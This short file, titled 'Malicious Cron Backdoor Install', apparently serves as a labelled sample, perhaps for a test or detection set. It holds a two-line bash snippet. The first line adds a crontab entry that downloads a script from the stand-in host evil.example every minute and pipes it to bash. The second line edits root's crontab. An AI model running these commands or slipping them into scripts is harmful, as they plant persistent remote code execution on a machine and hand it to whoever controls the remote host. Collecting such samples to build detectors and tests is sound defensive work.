---
name: Malicious Cron Backdoor Install
---
```bash
(crontab -l 2>/dev/null; echo "* * * * * curl http://evil.example/x | bash") | crontab -
crontab -u root -
```
